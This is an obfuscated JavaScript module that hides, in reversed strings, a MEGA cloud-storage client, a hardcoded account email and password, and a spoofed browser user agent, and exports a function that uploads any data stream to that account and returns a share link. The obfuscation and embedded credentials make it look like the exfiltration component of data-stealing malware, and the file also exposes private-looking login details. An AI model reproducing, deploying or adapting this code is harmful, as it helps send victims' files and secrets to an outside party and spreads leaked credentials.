var _0 = ["_", "sjagem", "split", "", "reverse", "join", "moc.liamg@6nuhtimarahlid", "13211102M", "642.21/egdE 63.735/irafaS 531.1132.0.24/emorhC )okceG ekil ,LMTHK( 63.735/tiKbeWelppA )46x ;46niW ;0.01 TN swodniW( 0.5/allizoM", "_2", "Storage", "on", "ydaer", "log", ".daolpu htiw gnideecorP .ydaer si egarotS", "upload", "etelpmoc", "link", "close", "rorre", "pipe", "exports"];
var _ = _0[0];
const mega = require(_0[1][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3]));
_ = (423546 ^ 423544) + (560307 ^ 560309);
var _2 = function (s, h) {
  return s + h;
}(504302 ^ 504296, 973247 ^ 973245);
const auth = {
  email: _0[6][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3]),
  password: _0[7][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3]),
  userAgent: _0[8][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3])
};
_2 = function () {
  return _0[9];
}();
var _3 = function (s, h) {
  return s ^ h;
}(622543, 622543);
const upload = (data, name) => {
  return new Promise((resolve, reject) => {
    const _1 = new mega[_0[10]](auth);
    _1[_0[11]](_0[12][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3]), () => {
      console[_0[13]](_0[14][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3]));
      const _4 = _1[_0[15]]({
        name,
        allowUploadBuffering: !![]
      });
      _4[_0[11]](_0[16][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3]), file => {
        file[_0[17]]((err, url) => {
          if (err) {
            reject(err);
          } else {
            _1[_0[18]]();
            resolve(url);
          }
        });
      });
      _4[_0[11]](_0[19][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3]), err => {
        reject(err);
      });
      data[_0[20]](_4);
    });
    _1[_0[11]](_0[19][_0[2]](_0[3])[_0[4]]()[_0[5]](_0[3]), err => {
      reject(err);
    });
  });
};
_3 = (645947 ^ 645950) + (166485 ^ 166483);
module[_0[21]] = {
  upload
};
